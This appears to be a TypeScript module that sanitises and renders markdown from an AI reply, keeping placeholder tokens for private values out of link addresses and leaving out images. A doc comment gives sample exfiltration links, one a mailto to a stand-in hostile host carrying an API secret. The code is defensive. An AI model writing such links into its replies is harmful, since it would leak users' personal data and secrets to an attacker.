import DOMPurify from "dompurify";
import { Marked, type TokensList } from "marked";
import type { Segment } from "../tokens/align";
import { Registry, SENTINEL, toSource } from "./sentinels";
import { tokenElement } from "./token";

const marked = new Marked({ gfm: true, breaks: true });

/** Images are left out: loading one would tell a third party what the reply contains. */
const SAFE = {
  ALLOWED_TAGS: [
    "a", "blockquote", "br", "code", "del", "em", "h1", "h2", "h3", "h4", "h5", "h6", "hr", "input", "li", "ol", "p",
    "pre", "strong", "table", "tbody", "td", "th", "thead", "tr", "ul",
  ],
  ALLOWED_ATTR: ["align", "checked", "class", "disabled", "href", "start", "type"],
  ALLOWED_URI_REGEXP: /^(?:https?|mailto|tel):/i,
  // The rule above is for addresses. DOMPurify would hold every other attribute to it.
  ADD_URI_SAFE_ATTR: ["align", "start", "type"],
  RETURN_DOM_FRAGMENT: true as const,
};

type BlockToken = TokensList[number];

/** Splits a reply into blocks. Each one can be rendered on its own. */
export function splitBlocks(segments: readonly Segment[], registry: Registry): BlockToken[] {
  return marked.lexer(toSource(segments, registry)).filter((token) => token.type !== "space");
}

export function renderBlock(token: BlockToken, registry: Registry): DocumentFragment {
  const html = marked.parser([token]);
  const fragment = DOMPurify.sanitize(html, SAFE) ?? document.createDocumentFragment();
  restoreAttributes(fragment, registry);
  restoreText(fragment, registry);
  decorate(fragment);
  return fragment;
}

export function renderMarkdown(segments: readonly Segment[], registry = new Registry()): DocumentFragment {
  const fragment = document.createDocumentFragment();
  for (const token of splitBlocks(segments, registry)) fragment.append(renderBlock(token, registry));
  return fragment;
}

/**
 * The destination of a link is something a machine executes: it never carries a
 * real value, whatever its scheme. The reply could ask to open
 * `https://example.com/?name=<PERSON_1>`, or prepare in one click a mail to a
 * hostile address with `mailto:x@evil.example?body=<API_SECRET_1>`. The address
 * keeps the token; the visible text of the link gets its values back.
 */
function restoreAttributes(root: DocumentFragment, registry: Registry): void {
  for (const link of root.querySelectorAll("a")) {
    const href = decode(link.getAttribute("href") ?? "");
    const restored = href.replace(SENTINEL, (_, digits: string) =>
      encodeURIComponent(registry.resolve(digits)?.token ?? ""),
    );
    if (restored) link.setAttribute("href", restored);
    link.target = "_blank";
    link.rel = "noopener noreferrer nofollow";
  }
  // The language of a code block is free text too.
  for (const code of root.querySelectorAll("[class]")) {
    const language = /^language-([\w+#-]{1,24})$/.exec(code.className);
    if (language) code.className = language[0];
    else code.removeAttribute("class");
  }
}

function decode(href: string): string {
  try {
    return decodeURI(href);
  } catch {
    return href;
  }
}

/** Replaces the markers with the elements that have two faces. Also used after syntax highlighting. */
export function restoreText(root: Node, registry: Registry): void {
  const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
  const nodes: Text[] = [];
  while (walker.nextNode()) {
    const node = walker.currentNode as Text;
    if (node.data.includes("\uE000")) nodes.push(node);
  }
  for (const node of nodes) {
    const parts = document.createDocumentFragment();
    let cursor = 0;
    for (const match of node.data.matchAll(SENTINEL)) {
      parts.append(node.data.slice(cursor, match.index));
      const item = registry.resolve(match[1]!);
      if (item) parts.append(tokenElement(item));
      cursor = match.index + match[0].length;
    }
    parts.append(node.data.slice(cursor));
    node.replaceWith(parts);
  }
}

function decorate(root: DocumentFragment): void {
  for (const table of root.querySelectorAll("table")) {
    const scroller = document.createElement("div");
    scroller.className = "md-table";
    scroller.tabIndex = 0;
    table.replaceWith(scroller);
    scroller.append(table);
  }
  for (const box of root.querySelectorAll("input")) {
    if (box.type !== "checkbox") box.remove();
    else box.disabled = true;
  }
}
